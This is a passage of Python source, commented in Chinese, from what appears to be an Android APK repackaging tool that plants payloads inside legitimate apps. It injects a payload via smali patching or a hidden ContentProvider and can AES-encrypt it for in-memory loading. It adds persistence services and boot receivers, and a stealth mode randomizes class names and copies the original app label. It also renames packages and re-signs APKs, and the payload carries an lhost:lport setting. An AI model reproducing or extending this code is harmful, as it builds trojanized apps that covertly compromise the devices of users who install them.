            Print.PrintInfo(f"    payload: {self.PayloadVars['descriptor']}")
            Print.PrintSuccess('    宿主 dex 未改动（由壳反射启动 payload）')
            return self.Report['inject']

        target = injector.ResolveTarget(
            self.Paths['smali'],
            self.ManifestInfo['package'],
            self.ManifestInfo['application'],
            self.ManifestInfo['launcher_activity'],
        )
        result = injector.InjectStart(target['smali_path'], vars=self.PayloadVars)

        self.Injected = result
        self.Report['inject'] = {
            'target_class': target['class'],
            'target_kind': target['kind'],
            'smali': os.path.relpath(target['smali_path'], self.Paths['work']),
            'payload_descriptor': self.PayloadVars['descriptor'],
            'guard_descriptor': self.PayloadVars.get('guard_descriptor'),
            'instruction': result.get('instruction'),
            'changed': result.get('changed'),
            'snippet_before': result.get('before'),
            'snippet_after': result.get('after'),
        }
        Print.PrintInfo(f"    注入点: {target['class']} ({target['kind']})")
        if result.get('changed'):
            Print.PrintSuccess('    已插入 invoke-static')
        else:
            self.Report['warnings'].append('payload 注入未发生变更（可能已注入过）')
        return result

    # --------------------------------------------------- 零改 dex 注入（模式 5/6）
    def InjectViaProvider(self, payload_root):
        """模式 5/6：不改宿主 dex，只加一个 ContentProvider 起 payload。

        模式 6 额外生成一个 Loader（AES 解密 assets/apkhook/payload.bin →
        InMemoryDexClassLoader → 反射调 start），provider 调的是 Loader。
        """
        loader_info = None
        invoke_override = None
        # 模式 6：provider/loader/probe 必须留在**明文** dex 里（系统要实例化 provider），
        # 只有 payload 本体加密进 assets，所以两者写到不同 smali 根目录。
        gen_root = payload_root
        if self.EncryptPayload:
            gen_root = self.Paths['wrapper_smali']
            os.makedirs(gen_root, exist_ok=True)
        if self.EncryptPayload:
            try:
                loader_info = BuildPayloadLoader(
                    gen_root, self.PayloadVars, seed=self.Args.seed,
                    min_sdk=int(self.Args.min_sdk
                                or self.ManifestInfo.get('min_sdk') or 0),
                    strategy=self.LoaderStrategy,
                    assets_dir=self.AssetRoot(),
                    log_name=features.stealth.LogFileName(self.StealthPlan)
                    if self.Stealth else None)
            except TypeError:
                # 生成器还不认识 min_sdk/strategy：低版本宿主只能退回明文 payload
                if self.LoaderStrategy != 'memory':
                    self.EncryptPayload = False
                    self.Report['payload_encrypted_fallback'] = True
                    Print.PrintError('    loader 不支持磁盘策略，payload 退回明文追加'
                                     '（等同模式 5）')
                    loader_info = None
                else:
                    loader_info = BuildPayloadLoader(gen_root, self.PayloadVars,
                                                     seed=self.Args.seed)
            self.PayloadLoaderInfo = loader_info
            if loader_info:
                invoke_override = (f"    invoke-static {{v0}}, "
                                   f"{loader_info['descriptor']}"
                                   "->run(Landroid/content/Context;)V\n")
                self.Report['loader_strategy'] = loader_info.get(
                    'strategy', self.LoaderStrategy)
                Print.PrintInfo(f"    loader: {loader_info['class']}"
                                f"（{loader_info.get('strategy', self.LoaderStrategy)}）")
        keep = self.KeepAlive(gen_root)
        self.Report['keepalive_service'] = keep.get('class') or ''
        info = BuildProvider(
            gen_root,
            self.ManifestInfo['package'],
            self.PayloadVars,
            seed=self.Args.seed,
            invoke_payload=not getattr(self.Args, 'no_payload_start', False),
            invoke_override=invoke_override,
            start_service=keep.get('class') or None,
            log_name=features.stealth.LogFileName(self.StealthPlan)
            if self.Stealth else None,
        )
        info['keep'] = keep
        self.ProviderInfo = info
        self.Report['inject'] = {
            'strategy': ('assets-encrypted-payload' if loader_info
                         else 'content-provider'),
            'provider_class': info['class'],
            'provider_descriptor': info['descriptor'],
            'authorities': info['authorities'],
            'payload_descriptor': self.PayloadVars['descriptor'],
            'guard_descriptor': self.PayloadVars.get('guard_descriptor'),
            'instruction': info['invoke'],
            'host_dex_modified': False,
            'payload_encrypted': self.EncryptPayload,
            'loader_strategy': ((loader_info or {}).get('strategy')
                                or (self.LoaderStrategy if loader_info else None)),
        }
        if loader_info:
            self.Report['inject']['loader_class'] = loader_info['class']
            self.Report['inject']['loader_descriptor'] = loader_info['descriptor']
            self.Report['inject']['payload_asset'] = \
                f'assets/{self.AssetRoot()}/payload.bin'
        Print.PrintInfo(f"    provider: {info['class']}")
        Print.PrintInfo(f"    authorities: {info['authorities']}")
        Print.PrintSuccess('    宿主 dex 未改动（零改 dex 注入）')
        return info

    # ------------------------------------------------------------ 模式兼容自查
    def CheckModeCompat(self):
        """按目标 APK 的 minSdk/targetSdk 检查所选模式能不能用，必要时自动降级。

        这里查的都是「静态就能确定」的事实：
          * 模式 6 的 InMemoryDexClassLoader 要 API 26+，minSdk 太低直接改回明文 payload；
          * 模式 1/3 的壳在 Android 15+ 会被 hidden API 拦，targetSdk 只是提示信号。
        """
        info = self.ManifestInfo or {}
        # 命令行显式指定的 --min-sdk/--target-sdk 会覆盖清单值，兼容判断也要按实际生效值来。
        min_sdk = int(self.Args.min_sdk or info.get('min_sdk') or 0)
        target_sdk = int(self.Args.target_sdk or info.get('target_sdk') or 0)
        notes = []

        if self.ProviderMode and self.EncryptPayload and min_sdk and min_sdk < 26:
            if self.StrictCompat:
                raise ToolError(
                    f'目标 minSdk={min_sdk} < 26，InMemoryDexClassLoader 不可用'
                    f'（模式 6 需要 Android 8.0+）；严格模式不改写加载器，'
                    f'请改用 -m 5，或加 --min-sdk 26 抬高 minSdk')
            # 3.0：低版本不再降级成明文——离线解密到 filesDir 再用 DexClassLoader 加载，
            # payload 依旧是加密的，只是加载器换一条腿。
            self.LoaderStrategy = 'disk'
            msg = (f'目标 minSdk={min_sdk} < 26：InMemoryDexClassLoader 不可用，'
                   f'已自动降级为磁盘 dex 加载（payload 仍保持加密）')
            notes.append(msg)
            Print.PrintInfo('    ' + msg)
            Print.PrintInfo('    适用机型: Android 5.0 ~ 17（磁盘 dex + DexClassLoader）')

        if self.WantShell:
            hint = (f'目标 targetSdk={target_sdk}：模式 {self.Args.mode} 的壳要靠隐藏 API 加载'
                    f'（Android 10+ 全部 denied，实测 Android 13/17 必崩；老机器请用 -m 6）'
                    f'解密后的宿主 dex')
            notes.append(hint)
            Print.PrintInfo('    适用机型: Android 5.0 ~ 14')
            Print.PrintError('    提示: 装到 Android 15/16/17 上会因为 hidden API 被拦而闪退；'
                             '新机型请用 -m 6')

        if self.ProviderMode:
            Print.PrintInfo('    适用机型: '
                            + ('Android 8.0 ~ 17' if self.EncryptPayload else 'Android 5.0 ~ 17'))

        if notes:
            self.Report['compat_notes'] = notes
        return notes

    # ---------------------------------------------------------------- 改清单
    def PatchManifest(self):
        path = os.path.join(self.Paths['apkdir'], 'AndroidManifest.xml')
        backup = os.path.join(self.Paths['work'], 'AndroidManifest.original.xml')
        FsSafe.copyfile(path, backup)

        want_shell = self.WantShell
        build_only = self.BuildOnly
        keep = getattr(self, 'KeepInfo', None) or (self.ProviderInfo or {}).get('keep')
        extra_perms = []
        if keep and not build_only:
            extra_perms = features.keepalive.ExtraPermissions(self.KeepAliveLevel)
        kwargs = {
            # 模式 4 只做兼容性整备：不动权限、不动 extractNativeLibs
            'permissions': (() if build_only else
                            (list(self.Options['UsesPermission']) +
                             list(self.Options.get('KeepAlivePermission', ())) +
                             extra_perms
                             if want_shell
                             else list(self.Options.get('KeepAlivePermission', ())) +
                             extra_perms)),
            'extract_native_libs': None if build_only else True,
            'meta_data': {},
        }

        # targetSdk：<24 会被 Android 14/15 拒装，自动上调
        target = self.Args.target_sdk
        if target is None:
            target = self.ManifestInfo['target_sdk'] or self.Options['MinInstallableTargetSdk']
            if target < self.Options['MinInstallableTargetSdk']:
                Print.PrintInfo(
                    f"    targetSdk={target} 过低，上调至 "
                    f"{self.Options['MinInstallableTargetSdk']}（否则 Android 14+ 拒装）")
                target = self.Options['MinInstallableTargetSdk']
        kwargs['target_sdk'] = target
        if self.Args.min_sdk is not None:
            kwargs['min_sdk'] = self.Args.min_sdk

        # 马甲包：改包名（类名会被补全成旧包名的绝对名，指向 dex 里的真实类）
        if getattr(self.Args, 'rename_package', None):
            kwargs['package_name'] = self.Args.rename_package
        if getattr(self.Args, 'label', None):
            kwargs['label'] = self.Args.label
        if getattr(self.Args, 'debuggable', False):
            kwargs['debuggable'] = True
        elif getattr(self.Args, 'no_debuggable', False):
            kwargs['debuggable'] = False

        # 壳 / payload 用的 assets 子目录名（--stealth 时随机，壳从 meta 里读）
        assets_root = self.AssetRoot()
        if assets_root != 'apkhook':
            kwargs['meta_data']['apkhook_assets'] = assets_root
        hidden = self.HiddenApiInfo(needed=bool(self.EncryptDex))
        kwargs['meta_data'].update(hidden['meta'])

        entry_parent = None
        if want_shell:
            # 注意：这里必须用"原始清单"的包名补全，dex 里的类路径不会随包名变
            original_app = NormalizeClassName(
                self.ManifestInfo['package'],
                self.ManifestInfo['application']) or 'android.app.Application'
            kwargs['application_name'] = self.Options['SteadyLauncherActivity']
            kwargs['meta_data']['app_name'] = original_app
            self.Report['shell_application'] = original_app
            entry_parent = self.Options['SteadyLauncherActivity']
            # 模式 1：payload 由壳自己反射启动（不注入宿主 dex），
            # 这里把启动类名写进 meta-data 供壳读取。
            if self.WantPayload and self.PayloadVars:
                payload_desc = self.PayloadVars.get('descriptor')
                if payload_desc:
                    payload_dotted = payload_desc.lstrip('L').rstrip(';').replace('/', '.')
                    kwargs['meta_data']['apkhook_payload'] = payload_dotted
                    self.Report['shell_payload'] = payload_dotted

        if self.ProviderMode and self.ProviderInfo:
            kwargs['provider'] = {
                'name': self.ProviderInfo['class'],
                'authorities': self.ProviderInfo['authorities'],
                'exported': False,
            }
            if entry_parent is None:
                entry_parent = NormalizeClassName(
                    self.ManifestInfo['package'],
                    self.ManifestInfo['application']) or 'android.app.Application'

        # 保活：主服务 + （full）JobService / 开机广播 / 看门狗
        services, receivers = ([], [])
        if keep:
            if keep.get('class'):
                kwargs['meta_data']['apkhook_keep'] = keep['class']
            for meta_key, comp_key in (('apkhook_keep_boot', 'boot'),
                                       ('apkhook_keep_job', 'job'),
                                       ('apkhook_keep_watchdog', 'watchdog'),
                                       ('apkhook_keep_alarm', 'alarm')):
                value = keep.get(comp_key)
                if isinstance(value, str) and value:
                    kwargs['meta_data'][meta_key] = value
            services, receivers = features.keepalive.ManifestSpec(
                keep, self.KeepAliveLevel)

        # --stealth：清单入口换成随机类名，关掉 debuggable，通知文案用原 App 名
        if self.Stealth and entry_parent:
            entry_cls = features.entry_class(self.StealthPlan)
            kwargs['application_name'] = entry_cls
            kwargs['debuggable'] = False
            if not kwargs.get('label'):
                kwargs['label'] = self.StealthLabel()
            self.Report['stealth'] = {
                'entry_class': entry_cls,
                'assets': assets_root,
                'log': features.stealth.LogFileName(self.StealthPlan),
                'parent': entry_parent,
            }
            Print.PrintInfo(f'    入口类: {entry_cls} -> {entry_parent}')

        if target >= 31:
            kwargs['ensure_exported'] = True

        changes = Patch(path, **kwargs)

        # 额外组件（JobService/广播/看门狗）单独走 ComponentTools：
        # ManifestTools.Patch 一次只认一个 service，不够保活全家桶用。
        if services or receivers:
            try:
                self.ComponentInfo = AddComponents(
                    path, services=services, receivers=receivers)
                changes['components'] = self.ComponentInfo
                # 保持 report 的旧字段（manifest_patch.service）可用：主前台服务仍按
                # v2 的形状汇报，下游脚本/自检都按这个键读。
                for spec in services:
                    if spec.get('foreground_service_type') is not None:
                        changes['service'] = {
                            'name': spec['name'],
                            'foreground_service_type': spec['foreground_service_type'],
                            'stop_with_task': spec.get('stop_with_task'),
                        }
                        break
                Print.PrintInfo(
                    f"    补充组件: {len(services)} 个 service / "
                    f"{len(receivers)} 个 receiver")
            except Exception as exc:  # noqa: BLE001
                self.Report['warnings'].append(f'补充保活组件失败: {exc}')
                Print.PrintInfo(f'    ! 补充保活组件失败: {exc}')

        self.Report['manifest_patch'] = changes

        if changes.get('package_name'):
            self.Report['warnings'].append(
                f"包名已改为 {changes['package_name']['to']}，"
                'dex 内类路径保持原样；如原 App 用自身包名做签名校验/推送注册，需自测')

        if target >= 31 and changes.get('exported_fixed'):
            Print.PrintInfo(f"    补齐 exported 的组件: {len(changes['exported_fixed'])} 个")
        if changes.get('permissions_added'):
            Print.PrintInfo(f"    新增权限: {len(changes['permissions_added'])} 个")
        if changes.get('package_name'):
            Print.PrintInfo(f"    包名: {changes['package_name']['from']} -> "
                            f"{changes['package_name']['to']}")
        if changes.get('label'):
            Print.PrintInfo(f"    显示名: {changes['label']['to']}")
        if changes.get('provider'):
            Print.PrintInfo(f"    provider: {changes['provider']['name']} "
                            f"(authorities={changes['provider']['authorities']})")
        return changes

    # ---------------------------------------------------------------- 回编译
    def Reassemble(self):
        self.DexBuilt = []
        if not self.RebuildAppDex:
            if self.ProviderMode:
                Print.PrintInfo(f'    模式 {self.Args.mode} 不改宿主 dex：'
                                '只编译 payload/provider 那个 dex')
                built = self.Paths['built']
                os.makedirs(built, exist_ok=True)
                out = os.path.join(built, 'payload.dex')
                Tools.smali2dex(self.Paths['payload_smali'], out, java=self.JavaPath)
                if not os.path.isfile(out):
                    raise ToolError(f'smali 回编译产物缺失: {out}')
                self.DexBuilt.append(('payload', out))
                self.Report['built_dexes'] = [
                    {'kind': 'payload', 'file': os.path.basename(out),
                     'size': os.path.getsize(out)}]
                Print.PrintInfo(f'    payload -> {os.path.basename(out)} '
                                f'({os.path.getsize(out)} B)')
                if self.EncryptPayload:
                    # 模式 6：provider/loader/probe 单独编一个明文 dex
                    wr_out = os.path.join(built, 'wrapper.dex')
                    Tools.smali2dex(self.Paths['wrapper_smali'], wr_out,
                                    java=self.JavaPath)
                    if not os.path.isfile(wr_out):
                        raise ToolError(f'smali 回编译产物缺失: {wr_out}')
                    self.DexBuilt.append(('wrapper', wr_out))
                    self.Report['built_dexes'].append(
                        {'kind': 'wrapper', 'file': os.path.basename(wr_out),
                         'size': os.path.getsize(wr_out)})
                    Print.PrintInfo(f'    wrapper -> {os.path.basename(wr_out)} '
                                    f'({os.path.getsize(wr_out)} B)')
                return self.DexBuilt
            if self.WantPayload and os.path.isdir(self.Paths['payload_smali']):
                built = self.Paths['built']
                os.makedirs(built, exist_ok=True)
                out = os.path.join(built, 'payload.dex')
                Tools.smali2dex(self.Paths['payload_smali'], out, java=self.JavaPath)
                if not os.path.isfile(out):
                    raise ToolError(f'smali 回编译产物缺失: {out}')
                self.DexBuilt.append(('payload', out))
                self.Report['built_dexes'] = [
                    {'kind': 'payload', 'file': os.path.basename(out),
                     'size': os.path.getsize(out)}]
                Print.PrintInfo(f'    payload -> {os.path.basename(out)} '
                                f'({os.path.getsize(out)} B)')
                if self.KeepInfo:
                    wr_out = os.path.join(built, 'wrapper.dex')
                    Tools.smali2dex(self.Paths['wrapper_smali'], wr_out,
                                    java=self.JavaPath)
                    if not os.path.isfile(wr_out):
                        raise ToolError(f'smali 回编译产物缺失: {wr_out}')
                    self.DexBuilt.append(('wrapper', wr_out))
                    self.Report['built_dexes'].append(
                        {'kind': 'wrapper', 'file': os.path.basename(wr_out),
                         'size': os.path.getsize(wr_out)})
                    Print.PrintInfo(f'    wrapper -> {os.path.basename(wr_out)} '
                                    f'({os.path.getsize(wr_out)} B)')
                return self.DexBuilt
            Print.PrintInfo(f'    模式 {self.Args.mode} 不改 dex，跳过回编译')
            return []
        appdir = self.Paths['smali']
        dirs = [d for d in os.listdir(appdir) if os.path.isdir(os.path.join(appdir, d))]
        dirs.sort(key=lambda d: (MultiDex.parse_dex_name(d + '.dex') is None,
                                 MultiDex.parse_dex_name(d + '.dex') or 0, d))
        if not dirs:
            self.Fail('没有可回编译的 smali 目录')

        built = self.Paths['built']
        jobs = []
        for name in dirs:
            jobs.append({'kind': 'app', 'src': os.path.join(appdir, name),
                         'out': os.path.join(built, f'app_{name}.dex'),
                         'label': name})
        if self.WantPayload and os.path.isdir(self.Paths['payload_smali']):
            jobs.append({'kind': 'payload', 'src': self.Paths['payload_smali'],
                         'out': os.path.join(built, 'payload.dex'),
                         'label': 'payload'})

        def work(job):
            Tools.smali2dex(job['src'], job['out'], java=self.JavaPath)
            if not os.path.isfile(job['out']):
                raise ToolError(f"smali 回编译产物缺失: {job['out']}")
            return job

        done = self.Parallel(work, jobs)
        for job in done:
            # app dex 不进 DexBuilt：LayoutDex 会按槽位用 built/app_<stem>.dex
            # 替换原 dex，重复登记会导致同名 dex 摆两次、dex 数量对不上。
            if job['kind'] != 'app':
                self.DexBuilt.append((job['kind'], job['out']))
            Print.PrintInfo(f"    {job['label']} -> {os.path.basename(job['out'])} "
                            f"({os.path.getsize(job['out'])} B)")

        self.Report['built_dexes'] = [
            {'kind': kind, 'file': os.path.basename(path), 'size': os.path.getsize(path)}
            for kind, path in self.DexBuilt
        ]
        return self.DexBuilt

    # ---------------------------------------------------------------- 摆 dex
    def LayoutDex(self):
        apkdir = self.Paths['apkdir']
        if self.BuildOnly:
            Print.PrintInfo('    模式 4 保留原始 dex 不变')
            self.Report['dex_layout'] = {'placed': [], 'final': MultiDex.summary(apkdir)}
            return []

        if self.EncryptPayload:
            # 模式 6：宿主 dex 原地不动；wrapper（provider/loader/probe）作为
            # 明文 classesN.dex 追加；payload 本体 AES 加密进 assets。
            # 运行时由 provider → Loader 用 InMemoryDexClassLoader 装进内存。
            encdir = os.path.join(apkdir, 'assets', self.AssetRoot())
            os.makedirs(encdir, exist_ok=True)
            encryptor = EncryptFile(self.Options)
            placed = []
            slot = MultiDex.next_slot(apkdir)
            for kind, path in self.DexBuilt:
                if kind == 'payload':
                    dst = os.path.join(encdir, 'payload.bin')
                    tmp = dst + '.plain'
                    FsSafe.copyfile(path, tmp)
                    try:
                        encryptor.EnCryptDexFile(olddexfile=tmp, newdexfile=dst)
                    finally:
                        if os.path.exists(tmp):
                            os.remove(tmp)
                    rel = os.path.relpath(dst, apkdir).replace(os.sep, '/')
                    placed.append({'slot': -1, 'name': rel, 'kind': kind,
                                   'size': os.path.getsize(dst), 'encrypted': True})
                    Print.PrintInfo(f'    {rel} <- {kind} (AES 加密，运行时内存加载)')
                    continue
                name = MultiDex.dex_name(slot)
                dst = os.path.join(apkdir, name)
                FsSafe.copyfile(path, dst)
                placed.append({'slot': slot, 'name': name, 'kind': kind,
                               'size': os.path.getsize(dst), 'encrypted': False})
                Print.PrintInfo(f'    {name} <- {kind} (明文，追加)')
                slot += 1
            self.Report['dex_layout'] = {
                'strategy': 'assets-encrypted-payload',
                'placed': placed,
                'final': MultiDex.summary(apkdir),
            }
            return placed

        if self.ProviderMode:
            # 模式 5：只在原有 dex 之后追加一个 payload dex，其余一律不动
            slot = MultiDex.next_slot(apkdir)
            placed = []
            for kind, path in self.DexBuilt:
                name = MultiDex.dex_name(slot)
                FsSafe.copyfile(path, os.path.join(apkdir, name))
                placed.append({'slot': slot, 'name': name, 'kind': kind,
                               'size': os.path.getsize(os.path.join(apkdir, name)),
                               'encrypted': False})
                Print.PrintInfo(f'    {name} <- {kind} (明文，追加)')
                slot += 1
            self.Report['dex_layout'] = {
                'strategy': 'append',
                'placed': placed,
                'final': MultiDex.summary(apkdir),
            }
            return placed

        # 先把宿主 dex 原样备份：strip_all 会把它们从 apkdir 里清掉，
        # 而模式 1/3 压根没重新编译 dex，后面要用备份的原始文件摆回去。
        host_orig = self.Paths['host_orig']
        os.makedirs(host_orig, exist_ok=True)
        host = []
        for _slot, dexname in MultiDex.scan(apkdir):
            stem = os.path.splitext(dexname)[0]
            keep = os.path.join(host_orig, dexname)
            if not os.path.isfile(keep):
                FsSafe.copyfile(os.path.join(apkdir, dexname), keep)
            built_one = os.path.join(self.Paths['built'], f'app_{stem}.dex')
            # 只有被注入过的那一个 dex 用回编译产物，其余用原始字节
            host.append(('app', built_one if os.path.isfile(built_one) else keep))

        removed = MultiDex.strip_all(apkdir)
        encryptor = EncryptFile(self.Options)
        placed = []

        if self.WantShell:
            shell = Tools.resolve(self.Options['SteadyDexFile'])
            if not os.path.isfile(shell):
                self.Fail(f'壳 dex 不存在: {shell}')
            shell_name = MultiDex.install_shell(apkdir, shell)
            placed.append({'slot': 0, 'name': shell_name, 'kind': 'shell',
                           'size': os.path.getsize(os.path.join(apkdir, shell_name)),
                           'encrypted': False})
            slot = 1
        else:
            slot = 0

        encrypt_mode = self.EncryptDex

        # 关键：加密后的 dex 绝不能叫 classesN.dex 放在 APK 根目录。
        # ART 的 DexFile::OpenZip 会把 zip 里所有 classes*.dex 一次性打开，
        # 其中任何一个不是合法 dex，整个 PathClassLoader 构造失败 →
        # 进程在跑我们任何一行代码之前就崩掉（打开即闪退）。
        # 所以统一塞进 assets/apkhook/dex/classesN.bin，由壳自己取出来解密。
        encdir = os.path.join(apkdir, 'assets', self.AssetRoot(), 'dex')
        if encrypt_mode:
            os.makedirs(encdir, exist_ok=True)

        def work(item):
            kind, path, index = item
            name = MultiDex.dex_name(index)
            if encrypt_mode:
                dst = os.path.join(encdir, os.path.splitext(name)[0] + '.bin')
                tmp = dst + '.plain'
                FsSafe.copyfile(path, tmp)
                try:
                    encryptor.EnCryptDexFile(olddexfile=tmp, newdexfile=dst)
                finally:
                    if os.path.exists(tmp):
                        os.remove(tmp)
                rel = os.path.relpath(dst, apkdir).replace(os.sep, '/')
            else:
                dst = os.path.join(apkdir, name)
                FsSafe.copyfile(path, dst)
                rel = name
            return {'slot': index, 'name': rel, 'kind': kind,
                    'size': os.path.getsize(dst), 'encrypted': encrypt_mode}

        wrap_path = None
        rest = []
        for kind, path in self.DexBuilt:
            if kind == 'wrapper':
                wrap_path = path
            else:
                rest.append((kind, path))
        items = host + rest
        jobs = [(kind, path, slot + i) for i, (kind, path) in enumerate(items)]
        if encrypt_mode:
            placed.extend(self.Parallel(work, jobs))
        else:
            placed.extend([work(job) for job in jobs])

        if wrap_path:
            name = MultiDex.dex_name(MultiDex.next_slot(apkdir))
            FsSafe.copyfile(wrap_path, os.path.join(apkdir, name))
            placed.append({'slot': -1, 'name': name, 'kind': 'wrapper',
                           'size': os.path.getsize(os.path.join(apkdir, name)),
                           'encrypted': False})
            Print.PrintInfo(f'    {name} <- wrapper (明文，保活服务)')

        self.Report['dex_layout'] = {
            'removed_original': [name for _slot, name in removed],
            'placed': placed,
            'final': MultiDex.summary(apkdir),
        }
        for item in placed:
            flag = '加密' if item['encrypted'] else '明文'
            Print.PrintInfo(f"    {item['name']} <- {item['kind']} ({flag})")
        return placed

    # ------------------------------------------------------------------ so
    def InstallLibs(self):
        apkdir = self.Paths['apkdir']
        shell_lib = Tools.resolve(self.Options['SteadyLibFile'])
        copied = []

        if self.WantShell:
            app_abis = [a for a in DetectAbis(apkdir)]
            if not app_abis:
                app_abis = ['arm64-v8a', 'armeabi-v7a']
                self.Report['warnings'].append(
                    'APK 没有 lib 目录，按 arm64-v8a + armeabi-v7a 补充壳库')
            if 'armeabi' in app_abis and 'armeabi-v7a' not in app_abis:
                app_abis = [a if a != 'armeabi' else 'armeabi-v7a' for a in app_abis]

            for abi in app_abis:
                src = os.path.join(shell_lib, abi, 'libsteady-lib.so')
                if not os.path.isfile(src):
                    self.Report['warnings'].append(f'壳库缺少 ABI {abi}，已跳过')
                    continue
                dst_dir = os.path.join(apkdir, 'lib', abi)
                os.makedirs(dst_dir, exist_ok=True)
                dst = os.path.join(dst_dir, 'libsteady-lib.so')
                FsSafe.copyfile(src, dst)
                copied.append({'abi': abi, 'size': os.path.getsize(dst)})
                Print.PrintInfo(f'    lib/{abi}/libsteady-lib.so ({os.path.getsize(dst)} B)')
        else:
            # 模式 2/4/5 不换壳，不需要 libsteady-lib.so
            app_abis = [a for a in DetectAbis(apkdir)]
            Print.PrintInfo('    不换壳，无需拷贝 libsteady-lib.so')

        align_report = []
        if self.Options['FixAppLibs'] and os.path.isdir(os.path.join(apkdir, 'lib')):
            results = align_dir(os.path.join(apkdir, 'lib'), page_size=PAGE_16K)
            for item in results:
                align_report.append({
                    'file': os.path.relpath(item['path'], apkdir).replace(os.sep, '/'),
                    'changed': item['changed'],
                    'pad': item['pad'],
                    'ok': item['ok'],
                    'errors': item['errors'],
                })
            changed = [r for r in align_report if r['changed']]
            if changed:
                Print.PrintInfo(f'    16KB 重对齐: {len(changed)} 个 .so')

        self.Report['libs'] = {'abis': app_abis, 'shell_copied': copied,
                               'elf_align': align_report}
        return copied

    # ------------------------------------------------------------------ 打包
    def Pack(self):
        page = int(self.Args.page_align or DEFAULT_PAGE_ALIGN)
        zipper = ApkZipper(
            self.Paths['apkdir'], self.Paths['out_apk'],
            page_align=page,
            store_libs=not self.Args.no_store_libs,
        )
        report = zipper.Build()
        self.Report['zip'] = {
            'outpath': report['outpath'],
            'entries': report['entries'],
            'stored': report['stored'],
            'deflated': report['deflated'],
            'size': report['size'],
            'warnings': report['warnings'],
        }
        if report['warnings']:
            self.Report['warnings'].extend(report['warnings'])
        Print.PrintInfo(f"    {report['outpath']} "
                        f"({Tools.human_size(report['size'])}, "
                        f"{report['entries']} entries)")
        return report

    # ------------------------------------------------------------------ 签名
    def Sign(self):
        if self.Args.no_sign:
            self.Report['warnings'].append('已按参数跳过签名，产物不可直接安装')
            return None
        ks = self.Keystore or {}
        keystore = (ks.get('path') or self.Args.keystore
                    or Tools.resolve(self.Options['Keystorefile']))
        ks_pass = (ks.get('store_pass') or self.Args.ks_pass
                   or self.Options['KeystorePass'])
        key_pass = (ks.get('key_pass') or self.Args.key_pass
                    or self.Options['KeyPass'])
        min_sdk = self.ManifestInfo['min_sdk'] or 21
        Tools.apksigner_sign(
            self.Paths['out_apk'], keystore, ks_pass, key_pass,
            min_sdk=min_sdk,
            v1=self.Args.v1, v2=self.Args.v2, v3=self.Args.v3,
            java=self.JavaPath,
        )
        self.Report['sign'] = {
            'keystore': os.path.abspath(keystore),
            'profile': ks.get('profile', 'legacy'),
            'cert_sha256': ks.get('sha256'),
            'v1': self.Args.v1, 'v2': self.Args.v2, 'v3': self.Args.v3,
            'min_sdk': min_sdk,
        }
        Print.PrintInfo(f'    已签名 (profile={ks.get("profile", "legacy")} '
                        f'v1={self.Args.v1} v2={self.Args.v2} v3={self.Args.v3})')
        return True

    # ------------------------------------------------------------------ 自检
    def SelfCheck(self):
        page = int(self.Args.page_align or DEFAULT_PAGE_ALIGN)
        report = Verify(self.Paths['out_apk'], page_align=page, java=self.JavaPath,
                        check_signature=not self.Args.no_sign)
        self.Report['verify'] = report
        Print.PrintRule('自检结果')
        PrintReport(report, printer=Print.PrintInfo)
        if not report['ok']:
            self.Report['errors'].extend(report['problems'])
        return report

    # ------------------------------------------------------------------ 体检
    def Analyze(self):
        """--analyze：只读体检，不改任何文件，输出 Android 5.0~17 兼容性报告。"""
        page = int(self.Args.page_align or DEFAULT_PAGE_ALIGN)
        report = Verify(self.Args.normal_apk, page_align=page, java=self.JavaPath,
                        check_signature=True)
        self.Report['analyze'] = report
        Print.PrintRule('APK 体检（未做任何修改）')
        PrintReport(report, printer=Print.PrintInfo)

        advice = []
        if not report['alignment'].get('ok', False):
            advice.append('对齐不合规：Android 11+ 可能装不上（resources.arsc 需 STORED+4 字节对齐）')
        if any(not elf.get('ok', True) for elf in report.get('elfs', [])):
            advice.append('存在 4KB 页对齐的 .so：Android 15+ 16KB 页设备会崩，用 -m 4 可自动修')
        if report.get('signature_verified') is False:
            advice.append('签名校验失败或未签名：安装前需重签')
        for item in report.get('android_matrix', []):
            if item.get('state') == 'fail':
                advice.append(item.get('note') or f"Android {item['android']} 不兼容")
        if advice:
            Print.PrintRule('建议')
            Print.PrintInfo('\n'.join('    - ' + line for line in advice))
        else:
            Print.PrintSuccess('    这个包本身已经满足 Android 5.0~17 的安装要求')
        self.Report['analyze_advice'] = advice
        return report

    # ---------------------------------------------------------------- 计划预览
    def Plan(self):
        """--dry-run：解包 + 读清单 + 打印将要执行的改动，不生成 APK。"""
        SafeExtractApk(self.Args.normal_apk, self.Paths['apkdir'])
        manifest = os.path.join(self.Paths['apkdir'], 'AndroidManifest.xml')
        info = ReadInfo(manifest)
        self.ManifestInfo = info
        target = self.Args.target_sdk or max(
            info['target_sdk'] or 0, self.Options['MinInstallableTargetSdk'])
        plan = [
            f"模式            : {self.Args.mode} ({MODES.get(self.Args.mode, '?')})",
            f"包名            : {info['package']}"
            + (f" -> {self.Args.rename_package}" if getattr(self.Args, 'rename_package', None) else ''),
            f"显示名          : {info.get('label') or '(资源引用)'}"
            + (f" -> {self.Args.label}" if getattr(self.Args, 'label', None) else ''),
            f"targetSdk       : {info['target_sdk']} -> {target}",
            f"minSdk          : {info['min_sdk']}"
            + (f" -> {self.Args.min_sdk}" if self.Args.min_sdk else '（不变）'),
            f"Application     : {NormalizeClassName(info['package'], info['application'])}",
            f"启动 Activity   : {NormalizeClassName(info['package'], info['launcher_activity'])}",
            f"dex 数量        : {len(DexSlots(self.Paths['apkdir']))}",
            f"ABI             : {', '.join(DetectAbis(self.Paths['apkdir'])) or '(无 lib 目录)'}",
            f"并发任务数      : {self.Jobs}",
        ]
        if self.WantShell:
            plan.append('壳 Application  : %s（meta-data app_name 保存原 Application）'
                        % self.Options['SteadyLauncherActivity'])
        if self.ProviderMode:
            plan.append('注入方式        : ContentProvider（零改 dex，不换壳，不加密宿主 dex）')
        if self.WantPayload:
            plan.append(f'payload         : {self.Args.payload} '
                        f'{self.Args.lhost}:{self.Args.lport}')
        if self.BuildOnly:
            plan.append('模式 4 只修对齐/targetSdk/exported 并重签，不改 dex 内容')
        Print.PrintRule('执行计划（--dry-run：不改输入文件、不生成 APK）')
        Print.PrintInfo('\n'.join('    ' + line for line in plan))
        self.Report['plan'] = plan
        return plan

    # ------------------------------------------------------------------ 收尾
    def WriteReport(self):
        path = self.Paths['report']
        os.makedirs(os.path.dirname(path) or '.', exist_ok=True)
        self.Report['finished_at'] = time.strftime('%Y-%m-%d %H:%M:%S')
        self.Report['total_seconds'] = round(
            sum(t['seconds'] for t in self.Timings), 2) if self.Timings else 0
        try:
            with open(path, 'w', encoding='utf-8') as fp:
                json.dump(self.Report, fp, ensure_ascii=False, indent=2)
